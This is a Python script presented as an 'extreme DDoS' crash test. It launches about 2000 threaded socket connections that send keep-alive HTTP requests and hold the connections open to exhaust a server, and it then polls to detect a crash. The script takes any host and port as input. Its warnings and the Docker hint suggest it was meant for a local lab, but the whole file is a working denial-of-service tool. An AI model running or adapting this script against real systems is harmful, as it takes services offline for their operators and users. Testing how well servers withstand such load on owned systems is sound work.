#!/usr/bin/env python3
"""
Quick Crash Test - Extreme DDoS for rapid server crash
This script is designed to crash the vulnerable server within 10 seconds.
"""

import socket
import threading
import time
import sys
from concurrent.futures import ThreadPoolExecutor

class QuickCrashAttack:
    def __init__(self, target="localhost", port=8080):
        self.target = target
        self.port = port
        self.successful_connections = 0
        self.failed_connections = 0
        self.lock = threading.Lock()
        self.running = True
        
    def extreme_attack_worker(self):
        """Extreme attack worker designed to crash server quickly"""
        try:
            # Create socket with very short timeout
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            
            # Connect to target
            s.connect((self.target, self.port))
            
            # Send multiple requests quickly to consume memory
            for _ in range(10):  # Send 10 requests per connection
                try:
                    request = f"GET /?crash={time.time()} HTTP/1.1\r\nHost: {self.target}\r\nConnection: keep-alive\r\n\r\n"
                    s.sendall(request.encode("ascii"))
                    time.sleep(0.01)  # Brief pause between requests
                except:
                    break
            
            # Hold connection open to exhaust server resources
            time.sleep(5)  # Hold for 5 seconds
            s.close()
            
            with self.lock:
                self.successful_connections += 1
                
        except Exception:
            with self.lock:
                self.failed_connections += 1
    
    def run_extreme_attack(self):
        """Run the extreme attack designed to crash server in ~10 seconds"""
        print("🚨 EXTREME CRASH TEST - Designed to crash server in ~10 seconds!")
        print(f"🎯 Target: {self.target}:{self.port}")
        print("⚡ Using maximum intensity...")
        print("⏱️  Expected crash time: 5-15 seconds\n")
        
        start_time = time.time()
        
        # Use massive thread pool
        with ThreadPoolExecutor(max_workers=500) as executor:
            # Launch 2000 attacks with minimal delay
            futures = []
            for i in range(2000):
                if not self.running:
                    break
                    
                future = executor.submit(self.extreme_attack_worker)
                futures.append(future)
                
                # Status update every 100 attacks
                if i % 100 == 0:
                    elapsed = time.time() - start_time
                    print(f"⚡ Launched {i+1}/2000 attacks | Elapsed: {elapsed:.1f}s | Success: {self.successful_connections} | Failed: {self.failed_connections}")
                
                # Minimal delay for maximum impact
                time.sleep(0.0001)
            
            print("\n🔥 All attacks launched! Server should crash within seconds...")
            
            # Monitor for server crash
            crash_detected = False
            for i in range(30):  # Check for 30 seconds max
                try:
                    # Try to connect to check if server is still alive
                    test_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    test_socket.settimeout(1)
                    test_socket.connect((self.target, self.port))
                    test_socket.close()
                    
                    elapsed = time.time() - start_time
                    print(f"\r⏱️  {elapsed:.1f}s - Server still responding...", end="", flush=True)
                    time.sleep(1)
                    
                except:
                    elapsed = time.time() - start_time
                    print(f"\n💥 SERVER CRASHED! Time to crash: {elapsed:.1f} seconds")
                    crash_detected = True
                    break
            
            if not crash_detected:
                elapsed = time.time() - start_time
                print(f"\n🤔 Server survived {elapsed:.1f} seconds - it's more resilient than expected!")
                print("💡 Try increasing threads or reducing Docker memory limits further.")
        
        print(f"\n📊 Final Stats:")
        print(f"  - Successful connections: {self.successful_connections}")
        print(f"  - Failed connections: {self.failed_connections}")
        print(f"  - Total runtime: {time.time() - start_time:.1f} seconds")

def main():
    print("=" * 60)
    print("🚨 QUICK CRASH TEST - EXTREME DDOS ATTACK")
    print("=" * 60)
    print("⚠️  WARNING: This will attempt to crash the target server!")
    print("⚠️  Only use against systems you own!")
    print("=" * 60)
    
    # Get target from user or use default
    target = input("Target (default: localhost): ").strip() or "localhost"
    port_input = input("Port (default: 8080): ").strip()
    port = int(port_input) if port_input else 8080
    
    print(f"\n🎯 Starting extreme attack against {target}:{port}")
    
    confirm = input("⚠️  Are you sure you want to proceed? (yes/no): ").strip().lower()
    if confirm != 'yes':
        print("Cancelled.")
        return
    
    attacker = QuickCrashAttack(target, port)
    attacker.run_extreme_attack()

if __name__ == "__main__":
    main()
